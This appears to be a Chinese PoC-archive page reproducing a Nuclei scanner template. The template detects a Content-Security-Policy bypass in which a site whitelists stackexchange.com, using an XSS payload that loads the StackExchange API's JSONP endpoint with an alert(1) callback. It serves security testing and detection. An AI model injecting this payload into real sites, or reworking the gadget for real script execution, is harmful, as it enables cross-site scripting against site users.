---
title: 'stackexchange-api-csp-bypass: Content-Security-Policy Bypass - StackExchange API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: StackExchange API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/stackexchange-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/54FwTusNlwdJjJv58JxQxvW4ZprQo_5unUpRCHm4ZNIXGe1sk3dbjjBQBPRqhY4w1nCIOhHxqUvNKLQOTktkJIUbZVHDFCM2NmpcSD-jPRpKSlUjr4vzJWlsQxr9Zg
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://security.stackexchange.com/questions/276625/bypassing-csp-and-implementing-xss-attack
- https://stackoverflow.com/questions/69928095/content-security-policy-bypass
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
---

# stackexchange-api-csp-bypass: Content-Security-Policy Bypass - StackExchange API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/54FwTusNlwdJjJv58JxQxvW4ZprQo_5unUpRCHm4ZNIXGe1sk3dbjjBQBPRqhY4w1nCIOhHxqUvNKLQOTktkJIUbZVHDFCM2NmpcSD-jPRpKSlUjr4vzJWlsQxr9Zg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：StackExchange API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: stackexchange-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - StackExchange API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,stackexchange-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "stackexchange.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: stackexchange_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.stackexchange.com/2.2/me?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "stackexchange_api_csp_xss == true"
# digest: 4a0a00473045022100ea143929562383d79ca7d2a22669edc1ccce852b5463bf861ce6cb18cb96c14602207a3666ab57b6283da44fff60d56f90825d143f1961075743d0cf6a67ebee181d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_stackexchange-api-csp-bypass-content-security-policy-bypass-stackexchange-api.yaml`](../../pocs/2025/2025_stackexchange-api-csp-bypass-content-security-policy-bypass-stackexchange-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/stackexchange-api-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://security.stackexchange.com/questions/276625/bypassing-csp-and-implementing-xss-attack
- https://stackoverflow.com/questions/69928095/content-security-policy-bypass
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
